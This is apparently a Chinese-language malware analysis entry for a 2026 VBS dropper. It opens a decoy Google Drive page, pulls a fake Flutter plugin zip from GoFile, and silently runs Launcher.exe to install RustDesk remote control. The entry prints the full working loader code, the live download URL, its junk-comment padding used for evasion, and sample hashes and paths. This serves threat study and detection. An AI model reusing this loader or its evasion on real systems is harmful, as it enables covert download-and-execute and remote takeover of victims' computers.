# [sample] Windows 2026-06 垃圾注释膨胀 VBS 借假谷歌网盘与 GoFile 伪装 Flutter 插件投递 RustDesk 远控实样

* **攻击类型**：高危权限诱导 · 商业/开源远程桌面工具（RustDesk）武器化滥用（126 KB 垃圾注释壳 VBS 加载器 + 假 Google Drive 掩护跳转 + GoFile 公有网盘载荷投递）
* **活跃时间与地区**：2026-06-11（MalwareBazaar 首次捕获） · 样本内嵌葡萄牙语开发注释 · 原文未披露具体受害国家、发案数、感染量或涉案金额
* **涉事软件与样本**：原始诱饵文件名 `PL10-03-2026L.vbs`（`126,178` 字节，外贸装箱单命名诱饵） · 伪装开发插件包 `flutter_custom_cursor_plugin.zip`（内含执行程序 `Launcher.exe`） · 武器化远控工具 `RustDesk` · 掩护跳转地址 `hxxps://drive[.]google[.]com/file/d/` · 载荷托管域 `hxxps://store-eu-par-1[.]gofile[.]io/download/direct/9a864a35-df02-44aa-8a33-53c862cf6a96/flutter_custom_cursor_plugin[.]zip` · 落地目录 `C:\Users\Public\flutter_custom_cursor_plugin` · SHA-256 `0dff181b29d64aa245f8da5cebc1788e7f13e2600e03574c236508659b15c16c` · 本地样本总库路径：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/raw_archives/RustDesk-RMM-Abuse_0dff181b29d6_0dff181b29d64aa245f8da5cebc1788e7f13e2600e03574c236508659b15c16c.zip`、`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/payloads/RustDesk-RMM-Abuse_0dff181b29d64aa2.vbs`（归档副本：`corpus/samples/unpacked/0dff181b29d64aa2/0dff181b29d64aa245f8da5cebc1788e7f13e2600e03574c236508659b15c16c.vbs`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与引流（外贸装箱单诱饵投递）

* **行为序列与强迫交互**：
  1. 攻击者将投递脚本命名为 `PL10-03-2026L.vbs`（模拟外贸单证/装箱单编号格式），结合带外技术支持、单据核验或远程协作场景诱导目标用户在 Windows 端下载并双击运行。
  2. 脚本内部在首尾填充了大量重复伪随机字符注释，将仅约 43 行的有效逻辑膨胀至 `126,178` 字节，降低传统安全检测对短小脚本投递器的敏感度。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段邮件或聊天对话具体话术。

![阶段 1 实景（同行为序列系统/机制真实参照）：带外协助/单据核验场景下引导用户在 Windows 端启动远程协助或运行协作程序的入口界面参照（画面实景：Windows Quick Assist 窗口标题 Get help，说明“Let someone you trust view your screen or take control of your PC”，含 Security code from assistant 标签、Enter code 输入框与灰色 Submit 按钮）](../../assets/samples/windows/ref_lab_win_remote_assist_step1_code.png)

#### 阶段 2：前台掩护跳转与公有网盘静默下载

* **行为序列与强迫交互**：
  1. 用户双击运行 `PL10-03-2026L.vbs` 后，脚本首先调用 `wsh.Run "https://drive.google.com/file/d/", 1, False` 在前台拉起浏览器打开 Google Drive 页面，制造“正在打开共享云盘文件”的假象以转移受害者注意力。
  2. 与此同时，脚本在后台通过 `WinHttp.WinHttpRequest.5.1` 向欧洲公有文件托管平台 GoFile 直链（`store-eu-par-1[.]gofile[.]io/.../flutter_custom_cursor_plugin[.]zip`）发起同步 GET 请求，利用 `ADODB.Stream` 将压缩包写入公共目录 `C:\Users\Public\flutter_custom_cursor_plugin.zip`。
  3. 随后通过 `Shell.Application` 的 `NameSpace(...).CopyHere` 将压缩包解压至 `C:\Users\Public\flutter_custom_cursor_plugin`，等待 3 秒后以隐藏窗口模式（`wsh.Run ..., 0, False`）静默启动其中的 `Launcher.exe`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段对外诱骗文案；脚本源码内仅含攻击者编写的葡萄牙语阶段注释（`' Abre a tela de confirmação` 意为「打开确认界面」、`' Abre o manual` 意为「打开手册」等）。

#### 阶段 3：UAC 提权放行与 RustDesk 权限确认

* **行为序列与强迫交互**：
  1. 在脚本拉起伪装为 Flutter 光标插件的 `Launcher.exe` 后，若负载或二次封装的远控安装器触发管理员权限请求（如写入受保护路径、安装系统服务以规避 UAC 键鼠控制限制），Windows 安全桌面会弹出 UAC 提权确认框（未签名加载器则呈现未知发布者黄色告警框）。
  2. 在受害者此前已受“单据打开/插件安装/远程协助”心理预期铺垫的情况下，攻击者诱导或迫使受害者点击「Yes」完成提权放行（注：实样 VBS 本身未包含 RustDesk 二进制本体，本阶段为同序列 RustDesk 安装放行机制）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

![阶段 3 实景（同行为序列系统/机制真实参照）：Windows 11 安全桌面 User Account Control (UAC) 未知发布者黄色告警弹窗，询问「Do you want to allow this app from an unknown publisher to make changes to your device?」（Publisher: Unknown），含凭据输入栏与 Yes / No 按钮](../../assets/samples/windows/ref_official_win11_uac_unsigned_warning.png)

#### 阶段 4：RustDesk 远控上线与桌面接管

* **行为序列与强迫交互**：
  1. 预配置的 `RustDesk` 远程桌面代理在受害者终端启动并建立远程连接通道。
  2. 攻击者随后可获取受害者桌面画面、键鼠控制权以及文件传输通道，进而开展内部资产窃密或横向操作。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

![阶段 4 实景（同行为序列 RustDesk 远控会话界面真实参照）：Windows 10 环境中运行的 RustDesk 远程桌面客户端，展示本机 ID/密码面板、远程连接控制栏、已建立的远程会话窗口及权限图标（键鼠控制、剪贴板、音频与文件传输）](../../assets/samples/windows/official_rmm_rustdesk_win10_ui.png)

---

### 真实样本静态逆向与代码对抗特征

* **关键有效 VBS 载荷代码**（剥离首尾 124 KB 重复注释壳后，位于第 202–261 行）：

```vbscript
Option Explicit

Dim zipURL, zipPath, destFolder, scriptToRun
Dim objWinHttp, objADOStream, objFSO, shell, wsh

Set objFSO = CreateObject("Scripting.FileSystemObject")
Set shell = CreateObject("Shell.Application")
Set wsh = CreateObject("WScript.Shell")

' Abre a tela de confirmação
On Error Resume Next
wsh.Run "https://drive.google.com/file/d/", 1, False
On Error GoTo 0

zipURL = "https://store-eu-par-1.gofile.io/download/direct/9a864a35-df02-44aa-8a33-53c862cf6a96/flutter_custom_cursor_plugin.zip"
zipPath = "C:\Users\Public\flutter_custom_cursor_plugin.zip"
destFolder = "C:\Users\Public\flutter_custom_cursor_plugin"
scriptToRun = destFolder & "\Launcher.exe"

If Not objFSO.FileExists(zipPath) Then
    Set objWinHttp = CreateObject("WinHttp.WinHttpRequest.5.1")
    On Error Resume Next
    objWinHttp.Open "GET", zipURL, False
    objWinHttp.Send
    If Err.Number <> 0 Then WScript.Quit
    On Error GoTo 0

    If objWinHttp.Status = 200 Then
        Set objADOStream = CreateObject("ADODB.Stream")
        objADOStream.Type = 1
        objADOStream.Open
        objADOStream.Write objWinHttp.ResponseBody
        objADOStream.SaveToFile zipPath, 2
        objADOStream.Close
        Set objADOStream = Nothing
    Else
        WScript.Quit
    End If

    If Not objFSO.FolderExists(destFolder) Then objFSO.CreateFolder(destFolder)
    shell.NameSpace(destFolder).CopyHere shell.NameSpace(zipPath).Items, 4
    WScript.Sleep 3000
End If

If objFSO.FileExists(scriptToRun) Then
    wsh.Run """" & scriptToRun & """", 0, False
End If
```

* **对抗特征与静态边界**：
  1. **126 KB 垃圾注释膨胀**：有效代码前后共穿插数百行相同的 `'363690136FG369012936489184B...MADUROU...QWERTYUIOPLKDOYDOO...DOMCHI...` 单行注释，使整文件体积达到 `126,178` 字节（纯可打印文本），旨在稀释文件特征并干扰定长窗口静态扫描器。
  2. **前台诱饵障眼法 + 公有网盘投递**：通过正常窗口拉起 `https://drive.google.com/file/d/` 掩护后台 `WinHttp` + `ADODB.Stream` 从 GoFile 下载伪装开发插件包，落地 `C:\Users\Public\` 后静默调用 `Launcher.exe`。
  3. **静态分析边界**：VBS 本体完整确认了假谷歌网盘跳转、GoFile 载荷拉取与 `Launcher.exe` 静默执行链；`RustDesk` 远控代理本体封装在下游 `flutter_custom_cursor_plugin.zip` 内，归因依据为关联事件与情报标签。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无新增外部权威网页报告（本案基于 MalwareBazaar 实时捕获样本及站内关联事件档案 `[APT] MuddyWater借合法云盘投递伪装文件夹LNK诱导安装RMM远控` 整理）
* **真实下载样本**：
  * 样本来源：`MalwareBazaar` 实时捕获样本（`2026-06-11`，情报标签 `rustdesk, vbs`）
  * 完整 SHA-256：`0dff181b29d64aa245f8da5cebc1788e7f13e2600e03574c236508659b15c16c`
  * 本地 `样本总库_All_Samples` 路径：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/raw_archives/RustDesk-RMM-Abuse_0dff181b29d6_0dff181b29d64aa245f8da5cebc1788e7f13e2600e03574c236508659b15c16c.zip`、`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/payloads/RustDesk-RMM-Abuse_0dff181b29d64aa2.vbs`
  * 归档副本路径：`corpus/samples/unpacked/0dff181b29d64aa2/0dff181b29d64aa245f8da5cebc1788e7f13e2600e03574c236508659b15c16c.vbs`、`corpus/samples/raw/0dff181b29d64aa2/0dff181b29d64aa245f8da5cebc1788e7f13e2600e03574c236508659b15c16c.zip`
